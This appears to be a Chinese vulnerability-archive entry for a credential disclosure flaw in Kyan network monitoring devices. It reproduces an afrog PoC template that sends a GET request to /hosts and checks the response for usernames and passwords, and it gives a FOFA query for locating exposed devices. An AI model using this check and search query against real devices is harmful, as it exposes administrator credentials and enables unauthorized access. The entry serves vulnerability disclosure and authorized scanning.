---
title: 'kyan-network-monitoring-account-password-leakage: Kyan 网络监控设备 hosts 账号密码泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Kyan网络监控设备
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/kyan-network-monitoring-account-password-leakage.yaml
biupoc_url: https://poc.biu.life/ti/6hyph3vg6vvxxGaXrsmMiQ6oEVu5prLwxdP0RQ4XKrxp623cLHqRnTBhgfT5WbibVrI4FE7YLoDFk8ySwhABtYQBtZoF4MlwbT4YY4q8BvNbrmZHaj4pzn3mnMZ9sv_ONzxKkfVkcwPd51D4KtKrugpjMrAFXjnDeMbMIVn_9148ySQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-hosts-%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20hosts%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
- https://github.com/zeroChen00/exp-poc/blob/main/Kyan%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3858361.html
- http://download.csdn.net/blog/column/12593339/137346960
- https://wiki.timlzh.com/Qingy-Wiki/IOT%E5%AE%89%E5%85%A8/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://cve.imfht.com/poc_detail/a63750d8de41779aea60eb0b025c5018c22d216e
---

# kyan-network-monitoring-account-password-leakage: Kyan 网络监控设备 hosts 账号密码泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6hyph3vg6vvxxGaXrsmMiQ6oEVu5prLwxdP0RQ4XKrxp623cLHqRnTBhgfT5WbibVrI4FE7YLoDFk8ySwhABtYQBtZoF4MlwbT4YY4q8BvNbrmZHaj4pzn3mnMZ9sv_ONzxKkfVkcwPd51D4KtKrugpjMrAFXjnDeMbMIVn_9148ySQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kyan网络监控设备
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kyan 网络监控设备 存在账号密码泄露漏洞，攻击者通过漏洞可以获得账号密码和后台权限fofa: title="platform - Login"

## PoC

```yaml
id: kyan-network-monitoring-account-password-leakage

info:
  name: Kyan 网络监控设备 hosts 账号密码泄露漏洞
  author: B1anda0
  severity: high
  verified: true
  description: |-
    Kyan 网络监控设备 存在账号密码泄露漏洞，攻击者通过漏洞可以获得账号密码和后台权限
    fofa: title="platform - Login"
  tags: kyan,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /hosts
    expression: response.status == 200 && response.body.bcontains(b'UserName=') && response.body.bcontains(b'Password=')
expression: r0()
```

独立文件：[`pocs/2025/2025_kyan-network-monitoring-account-password-leakage-kyan-网络监控设备-hosts-账号密码泄露漏洞.yaml`](../../pocs/2025/2025_kyan-network-monitoring-account-password-leakage-kyan-网络监控设备-hosts-账号密码泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/kyan-network-monitoring-account-password-leakage.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-hosts-%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20hosts%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
- https://github.com/zeroChen00/exp-poc/blob/main/Kyan%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3858361.html
- http://download.csdn.net/blog/column/12593339/137346960
- https://wiki.timlzh.com/Qingy-Wiki/IOT%E5%AE%89%E5%85%A8/Kyan/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E/Kyan%20%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.html
- https://cve.imfht.com/poc_detail/a63750d8de41779aea60eb0b025c5018c22d216e
